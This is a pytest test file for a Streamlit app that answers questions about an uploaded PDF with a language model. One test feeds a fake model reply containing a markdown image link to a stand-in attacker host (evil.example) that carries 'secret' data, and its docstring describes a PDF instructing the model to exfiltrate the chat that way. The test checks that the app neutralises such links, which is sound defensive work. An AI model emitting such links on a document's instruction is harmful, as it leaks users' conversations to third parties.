"""The Streamlit app, driven without a browser."""

import re
from pathlib import Path

import pytest
from conftest import FakeModel, make_pdf
from streamlit.testing.v1 import AppTest

from src import models

APP = str(Path(__file__).resolve().parent.parent / "app.py")


@pytest.fixture
def model(monkeypatch):
    fake = FakeModel()
    monkeypatch.setattr("src.models.get_chat_model", lambda: fake)
    monkeypatch.setenv("GROQ_API_KEY", "test-value")
    return fake


def open_app() -> AppTest:
    return AppTest.from_file(APP, default_timeout=30).run()


def with_pdf(app: AppTest, data: bytes, name: str = "handbook.pdf") -> AppTest:
    return app.file_uploader[0].upload(name, data, "application/pdf").run()


def test_an_answer_shows_its_page_numbers(model, handbook):
    model.answers = ["24 days [page 1]."]
    app = with_pdf(open_app(), handbook)
    app.chat_input[0].set_value("How many days of paid leave do I get per year?").run()
    assert not app.exception
    assert app.chat_message[1].caption[0].value == "Source: page 1"
    assert "24 days of paid leave" in app.chat_message[1].text[0].value


def test_an_answer_without_a_page_says_so(model, handbook):
    model.answers = ["24 days."]
    app = with_pdf(open_app(), handbook)
    app.chat_input[0].set_value("How many days?").run()
    assert app.chat_message[1].caption[0].value.startswith("The answer names no page.")


def test_an_answer_cannot_load_a_picture_or_hide_the_target_of_a_link(model, handbook):
    """A PDF could tell the model to write a picture link that carries the chat to a stranger."""
    model.answers = ["Look ![x](http://evil.example/?d=secret) and [here](http://evil.example)."]
    app = with_pdf(open_app(), handbook)
    app.chat_input[0].set_value("How many days?").run()
    shown = app.chat_message[1].markdown[0].value
    assert "![" not in shown and re.search(r"(?<!\\)\[", shown) is None


def test_a_new_file_ends_the_old_chat(model, handbook):
    model.answers = ["24 days [page 1]."]
    app = with_pdf(open_app(), handbook)
    app.chat_input[0].set_value("How many days?").run()
    assert len(app.session_state["messages"]) == 2
    with_pdf(app, make_pdf(["Another text."]), "other.pdf")
    assert app.session_state["messages"] == []


def test_a_broken_or_removed_file_leaves_no_document_behind(model, handbook):
    app = with_pdf(open_app(), handbook)
    with_pdf(app, b"broken", "broken.pdf")
    assert app.session_state["index"] is None and not app.chat_input
    app = with_pdf(open_app(), handbook)
    app.file_uploader[0].clear().run()
    assert app.session_state["index"] is None and not app.chat_input


def test_a_new_visitor_never_sees_the_document_of_another(model, handbook):
    """The index used to be saved on disk, and every new visitor got the last uploaded document."""
    first = with_pdf(open_app(), handbook)
    assert first.session_state["index"] is not None
    second = open_app()
    assert second.session_state["index"] is None
    assert "Upload a PDF" in second.info[0].value and not second.chat_input


def test_a_follow_up_question_gets_the_earlier_messages(model, handbook):
    model.answers = ["Second class.", "What may a hotel cost?", "90 euros."]
    app = with_pdf(open_app(), handbook)
    app.chat_input[0].set_value("Which train class is paid?").run()
    app.chat_input[0].set_value("And a hotel?").run()
    assert [message.markdown[0].value for message in app.chat_message] == [
        "Which train class is paid?", "Second class.", "And a hotel?", "90 euros."
    ]
    assert "Second class." in "\n".join(message.content for message in model.prompts[-1])


def test_another_file_with_the_same_name_replaces_the_first(model, handbook):
    app = with_pdf(open_app(), handbook)
    with_pdf(app, make_pdf(["A new text about parking."]))
    assert [chunk.page_content for chunk in app.session_state["index"].chunks] == ["A new text about parking."]


def test_a_scan_gets_a_clear_message(model):
    app = with_pdf(open_app(), make_pdf([""]))
    assert "no text" in app.error[0].value and not app.exception


def test_a_failed_download_of_a_search_model_is_explained(model, handbook, monkeypatch):
    monkeypatch.setattr("src.models.get_reranker", lambda: (_ for _ in ()).throw(models.SearchModelMissing()))
    app = with_pdf(open_app(), handbook)
    assert "needs the internet" in app.error[0].value and not app.chat_input


def test_a_failed_call_does_not_break_the_chat(model, handbook):
    app = with_pdf(open_app(), handbook)
    model.invoke = lambda messages: (_ for _ in ()).throw(RuntimeError("organization org_123"))
    app.chat_input[0].set_value("How many days?").run()
    assert "did not answer" in app.error[0].value and "org_123" not in app.error[0].value
    assert app.session_state["messages"] == []


def test_the_app_starts_without_a_key_when_the_model_is_local(monkeypatch):
    monkeypatch.setenv("CHAT_PROVIDER", "ollama")
    app = open_app()
    assert not app.error and any("runs on this computer" in caption.value for caption in app.caption)


def test_the_app_says_when_ollama_is_on_another_computer(monkeypatch):
    monkeypatch.setenv("CHAT_PROVIDER", "ollama")
    monkeypatch.setenv("OLLAMA_HOST", "http://10.1.2.3:11434")
    assert any("runs on 10.1.2.3" in caption.value for caption in open_app().caption)


def test_a_missing_key_is_explained(handbook):
    assert "GROQ_API_KEY" in open_app().error[0].value
